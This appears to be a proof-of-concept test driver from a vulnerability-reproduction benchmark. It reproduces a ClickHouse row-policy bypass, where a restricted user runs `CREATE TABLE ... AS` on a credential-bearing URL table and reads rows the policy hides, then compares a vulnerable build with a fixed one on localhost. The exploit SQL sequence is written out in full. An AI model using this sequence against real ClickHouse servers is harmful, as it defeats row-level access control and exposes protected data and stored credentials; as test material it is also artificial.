#!/usr/bin/env python3
"""vulnz-350 — ClickHouse `CREATE TABLE dst AS src` row-policy bypass.

The driver starts a real `clickhouse-server` of a given build, feeds it one
scenario over the HTTP interface, and reports machine-readable observations.

Scenario (as in the upstream regression test 06155):

  * a `URL` table `poc.url_src` whose engine holds credentials in the URL;
  * `poc_user` has `SELECT`, `SHOW COLUMNS`, `CREATE TABLE` on the database,
    `URL` and `TABLE ENGINE ON URL` grants, and a row policy `USING id = 1`;
  * `poc_user` runs `CREATE TABLE poc.copy_url AS poc.url_src`.

On a vulnerable build the copy inherits the credential-bearing engine but no
row policy, so the restricted user reads the row the policy hides.  On a fixed
build the copy is refused with ACCESS_DENIED (code 497).

The local HTTP endpoint requires HTTP basic auth (`poc_user:poc_password`), so
a successful read of the copy also proves that the copy kept the credentials.

Deterministic: fixed ports, fixed SQL, fixed payload, no external network.
"""

import argparse
import base64
import http.server
import json
import os
import re
import shutil
import signal
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request

CREDENTIALS = "poc_user:poc_password"
SECRET_ROW = (2, "TOPSECRET")
VISIBLE_ROW = (1, "alpha")
DATA_BODY = b"1,alpha\n2,TOPSECRET\n"

SERVER_START_TIMEOUT = 180


class DataHandler(http.server.BaseHTTPRequestHandler):
    """Tiny CSV endpoint that requires the credentials of the URL table."""

    expected_auth = "Basic " + base64.b64encode(CREDENTIALS.encode()).decode()

    def do_GET(self):  # noqa: N802 (http.server API)
        if self.headers.get("Authorization") != self.expected_auth:
            self.send_response(401)
            self.send_header("WWW-Authenticate", 'Basic realm="poc"')
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/csv")
        self.send_header("Content-Length", str(len(DATA_BODY)))
        self.end_headers()
        self.wfile.write(DATA_BODY)

    def log_message(self, *args):  # keep the log deterministic
        pass


def free_port_ok(port):
    with socket.socket() as s:
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            s.bind(("127.0.0.1", port))
        except OSError:
            return False
    return True


def wait_http(port, timeout=SERVER_START_TIMEOUT):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with urllib.request.urlopen(f"http://127.0.0.1:{port}/ping", timeout=2) as r:
                if r.status == 200:
                    return True
        except Exception:  # noqa: BLE001 - server is still starting
            time.sleep(0.25)
    return False


def http_query(port, sql, user="default", timeout=60):
    """POST one statement to the ClickHouse HTTP interface."""
    url = f"http://127.0.0.1:{port}/?user={user}"
    req = urllib.request.Request(url, data=sql.encode(), method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return 0, f"{type(e).__name__}: {e}"


def rows_of(body):
    """Normalize a TSV result to `id:secret` tokens."""
    out = []
    for line in body.splitlines():
        if not line.strip():
            continue
        parts = line.split("\t")
        if len(parts) >= 2:
            out.append(f"{parts[0]}:{parts[1]}")
        else:
            out.append(parts[0])
    return out


def error_code(body):
    m = re.search(r"Code: (\d+)", body)
    return m.group(1) if m else ""


def error_name(body):
    m = re.search(r"\(([A-Z][A-Z0-9_]+)\) \(version", body)
    return m.group(1) if m else ""


class Server:
    def __init__(self, binary, side, work_root, http_port, data_port):
        self.binary = binary
        self.side = side
        self.work = os.path.join(work_root, side)
        self.http_port = http_port
        self.data_port = data_port
        self.proc = None
        self.httpd = None

    def __enter__(self):
        shutil.rmtree(self.work, ignore_errors=True)
        os.makedirs(os.path.join(self.work, "data"), exist_ok=True)
        for sub in ("tmp", "access", "user_files", "format_schemas", "logs"):
            os.makedirs(os.path.join(self.work, sub), exist_ok=True)

        config = f"""<clickhouse>
    <logger>
        <level>warning</level>
        <log>{self.work}/logs/server.log</log>
        <errorlog>{self.work}/logs/server.err.log</errorlog>
    </logger>
    <listen_host>127.0.0.1</listen_host>
    <http_port>{self.http_port}</http_port>
    <tcp_port>{self.data_port + 1000}</tcp_port>
    <path>{self.work}/data/</path>
    <tmp_path>{self.work}/tmp/</tmp_path>
    <user_files_path>{self.work}/user_files/</user_files_path>
    <format_schema_path>{self.work}/format_schemas/</format_schema_path>
    <user_directories>
        <users_xml><path>{self.work}/users.xml</path></users_xml>
        <local_directory><path>{self.work}/access/</path></local_directory>
    </user_directories>
    <mark_cache_size>134217728</mark_cache_size>
    <disable_internal_dns_cache>1</disable_internal_dns_cache>
</clickhouse>
"""
        users = """<clickhouse>
  <profiles>
    <default><max_memory_usage>1000000000</max_memory_usage></default>
  </profiles>
  <users>
    <default>
      <password></password>
      <networks><ip>127.0.0.1</ip><ip>::1</ip></networks>
      <profile>default</profile>
      <quota>default</quota>
      <access_management>1</access_management>
    </default>
  </users>
  <quotas>
    <default><interval><duration>3600</duration></interval></default>
  </quotas>
</clickhouse>
"""
        with open(os.path.join(self.work, "config.xml"), "w", encoding="utf-8") as f:
            f.write(config)
        with open(os.path.join(self.work, "users.xml"), "w", encoding="utf-8") as f:
            f.write(users)

        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", self.data_port), DataHandler)
        self.httpd.daemon_threads = True
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

        self.proc = subprocess.Popen(
            [self.binary, "server", "--config-file=" + os.path.join(self.work, "config.xml")],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            cwd=self.work,
        )
        if not wait_http(self.http_port):
            err = ""
            try:
                with open(os.path.join(self.work, "logs", "server.err.log"), encoding="utf-8", errors="replace") as f:
                    err = f.read()[-4000:]
            except OSError:
                pass
            self.stop()
            raise RuntimeError(f"{self.side}: clickhouse-server did not start\n{err}")
        return self

    def query(self, sql, user="default"):
        return http_query(self.http_port, sql, user=user)

    def stop(self):
        if self.proc and self.proc.poll() is None:
            self.proc.send_signal(signal.SIGTERM)
            try:
                self.proc.wait(timeout=60)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait(timeout=30)
        self.proc = None
        if self.httpd:
            self.httpd.shutdown()
            self.httpd.server_close()
            self.httpd = None

    def __exit__(self, *exc):
        self.stop()
        logs = os.path.join(self.work, "logs")
        tail = ""
        err = os.path.join(logs, "server.err.log")
        if os.path.exists(err):
            with open(err, encoding="utf-8", errors="replace") as f:
                tail = f.read()
        # keep the last lines for the caller's log; empty means a quiet run
        self.error_log_tail = tail[-4000:]
        return False


def run_side(side, binary, work_root, http_port, data_port, obs, log):
    log(f"=== {side}: {binary}")

    with Server(binary, side, work_root, http_port, data_port) as srv:
        status, body = srv.query("SELECT version()")
        version = body.strip().splitlines()[-1] if status == 200 else "unknown"
        obs[f"{side}_version"] = version
        log(f"[{side}] version={version} (http {status})")

        setup = [
            "CREATE DATABASE IF NOT EXISTS poc",
            "CREATE USER poc_user",
            "GRANT CREATE TABLE, SHOW COLUMNS, SELECT ON poc.* TO poc_user",
            "GRANT URL ON *.* TO poc_user",
            "GRANT TABLE ENGINE ON URL TO poc_user",
            "CREATE TABLE poc.url_src (id UInt64, secret String) ENGINE = URL("
            f"'http://{CREDENTIALS}@127.0.0.1:{data_port}/data.csv', 'CSV')",
            "CREATE ROW POLICY pol ON poc.url_src FOR SELECT USING id = 1 TO poc_user",
        ]
        for stmt in setup:
            st, bd = srv.query(stmt)
            log(f"[{side}] setup {st} {stmt[:48]}... {error_name(bd)}{(' ' + error_code(bd)) if error_code(bd) else ''}")
            if st != 200:
                raise RuntimeError(f"{side}: setup failed for {stmt!r}: {bd}")

        # 1. the row policy is in force for the restricted user
        st, bd = srv.query("SELECT id, secret FROM poc.url_src ORDER BY id FORMAT TSV", user="poc_user")
        baseline = rows_of(bd) if st == 200 else []
        obs[f"{side}_baseline_rows"] = ",".join(baseline)
        log(f"[{side}] baseline SELECT as poc_user ({st}): {obs[f'{side}_baseline_rows'] or '-'}")

        # 2. the copy of the masked definition
        st, bd = srv.query("CREATE TABLE poc.copy_url AS poc.url_src", user="poc_user")
        obs[f"{side}_copy_status"] = str(st)
        obs[f"{side}_copy_created"] = "yes" if st == 200 else "no"
        obs[f"{side}_copy_error_code"] = error_code(bd) if st != 200 else ""
        obs[f"{side}_copy_error_name"] = error_name(bd) if st != 200 else ""
        obs[f"{side}_copy_error_row_policy"] = "yes" if "a row policy applies to it" in bd else "no"
        log(f"[{side}] CREATE TABLE poc.copy_url AS poc.url_src as poc_user -> {st}")
        if st != 200:
            log(f"[{side}]   {bd.strip()}")

        # 3. what the copy returns to the restricted user
        copy_rows = []
        if st == 200:
            st2, bd2 = srv.query("SELECT id, secret FROM poc.copy_url ORDER BY id FORMAT TSV", user="poc_user")
            if st2 == 200:
                copy_rows = rows_of(bd2)
            else:
                log(f"[{side}] read of the copy failed: {bd2.strip()}")
        obs[f"{side}_copy_rows"] = ",".join(copy_rows)
        hidden = f"{SECRET_ROW[0]}:{SECRET_ROW[1]}"
        obs[f"{side}_copy_leaks_hidden_row"] = "yes" if hidden in copy_rows else "no"
        log(f"[{side}] SELECT from the copy as poc_user: {obs[f'{side}_copy_rows'] or '-'}"
            f" (hidden row leaked: {obs[f'{side}_copy_leaks_hidden_row']})")

        # 4. control: without the row policy the same copy is legitimate
        srv.query("DROP ROW POLICY pol ON poc.url_src")
        st, bd = srv.query("CREATE TABLE poc.copy_ctrl AS poc.url_src", user="poc_user")
        obs[f"{side}_control_copy_after_policy_drop"] = "yes" if st == 200 else "no"
        log(f"[{side}] control: copy after DROP ROW POLICY -> {st}")
        if st != 200:
            log(f"[{side}]   {bd.strip()}")


def main(argv=None):
    ap = argparse.ArgumentParser(description="ClickHouse CREATE TABLE AS row-policy bypass PoC")
    ap.add_argument("--vuln-binary", required=True)
    ap.add_argument("--fixed-binary", required=True)
    ap.add_argument("--work-root", default=os.environ.get("POC_WORK_DIR", "/tmp/vulnz-350-work"))
    ap.add_argument("--vuln-http-port", type=int, default=18123)
    ap.add_argument("--vuln-data-port", type=int, default=18124)
    ap.add_argument("--fixed-http-port", type=int, default=18223)
    ap.add_argument("--fixed-data-port", type=int, default=18224)
    ap.add_argument("--json-out", default="")
    args = ap.parse_args(argv)

    lines = []

    def log(msg):
        print(msg, flush=True)
        lines.append(msg)

    obs = {}
    rc = 0
    try:
        for side, binary, hp, dp in (
            ("vuln", args.vuln_binary, args.vuln_http_port, args.vuln_data_port),
            ("fixed", args.fixed_binary, args.fixed_http_port, args.fixed_data_port),
        ):
            for port in (hp, dp):
                if not free_port_ok(port):
                    raise RuntimeError(f"port {port} is already in use")
            run_side(side, binary, args.work_root, hp, dp, obs, log)
    except Exception as e:  # noqa: BLE001
        log(f"ERROR: {e}")
        rc = 2

    def get(key, default=""):
        return obs.get(key, default)

    vuln_ok = (
        get("vuln_baseline_rows") == "1:alpha"
        and get("vuln_copy_created") == "yes"
        and get("vuln_copy_leaks_hidden_row") == "yes"
        and get("vuln_control_copy_after_policy_drop") == "yes"
    )
    fixed_ok = (
        get("fixed_baseline_rows") == "1:alpha"
        and get("fixed_copy_created") == "no"
        and get("fixed_copy_error_name") == "ACCESS_DENIED"
        and get("fixed_copy_error_row_policy") == "yes"
        and get("fixed_control_copy_after_policy_drop") == "yes"
    )
    checks = [
        {
            "name": "vulnerable build: row policy hides the secret row from poc_user",
            "status": "pass" if get("vuln_baseline_rows") == "1:alpha" else "fail",
            "observed": get("vuln_baseline_rows"),
        },
        {
            "name": "vulnerable build: CREATE TABLE AS the URL source is allowed",
            "status": "pass" if get("vuln_copy_created") == "yes" else "fail",
            "observed": f"http {get('vuln_copy_status')}",
        },
        {
            "name": "vulnerable build: the copy returns the row the policy hides",
            "status": "pass" if get("vuln_copy_leaks_hidden_row") == "yes" else "fail",
            "observed": get("vuln_copy_rows"),
        },
        {
            "name": "fixed build: same row policy still hides the secret row",
            "status": "pass" if get("fixed_baseline_rows") == "1:alpha" else "fail",
            "observed": get("fixed_baseline_rows"),
        },
        {
            "name": "fixed build: the copy is refused with ACCESS_DENIED (code 497)",
            "status": "pass"
            if get("fixed_copy_error_name") == "ACCESS_DENIED" and get("fixed_copy_error_code") == "497"
            else "fail",
            "observed": f"{get('fixed_copy_error_code')} {get('fixed_copy_error_name')}".strip(),
        },
        {
            "name": "fixed build: the refusal names the row policy",
            "status": "pass" if get("fixed_copy_error_row_policy") == "yes" else "fail",
            "observed": get("fixed_copy_error_row_policy"),
        },
        {
            "name": "fixed build: no copy is created",
            "status": "pass" if get("fixed_copy_created") == "no" else "fail",
            "observed": get("fixed_copy_created"),
        },
        {
            "name": "both builds: the copy is allowed once the row policy is gone (control)",
            "status": "pass"
            if get("vuln_control_copy_after_policy_drop") == "yes"
            and get("fixed_control_copy_after_policy_drop") == "yes"
            else "fail",
            "observed": f"vuln={get('vuln_control_copy_after_policy_drop')} fixed={get('fixed_control_copy_after_policy_drop')}",
        },
    ]
    passed = rc == 0 and vuln_ok and fixed_ok and all(c["status"] == "pass" for c in checks)

    digest = None
    if obs:
        import hashlib

        payload = "\n".join(f"{k}={obs[k]}" for k in sorted(obs))
        digest = "sha256:" + hashlib.sha256(payload.encode()).hexdigest()

    log("")
    log("--- observations ---")
    for key in sorted(obs):
        log(f"OBS {key}={obs[key]}")
    if digest:
        log(f"OBS evidence_digest={digest}")
    log(f"RESULT {'PASS' if passed else 'FAIL'}")

    machine = {
        "pass": passed,
        "checks": checks,
        "observations": obs,
        "evidence_digest": digest,
    }

    # Machine-readable block for verify.sh; nothing else on these lines.
    print("POCJSON_BEGIN")
    print(json.dumps(machine, indent=2, sort_keys=True))
    print("POCJSON_END")

    if args.json_out:
        with open(args.json_out, "w", encoding="utf-8") as f:
            json.dump(machine, f, indent=2, sort_keys=True)
            f.write("\n")

    return 0 if passed else 1


if __name__ == "__main__":
    sys.exit(main())
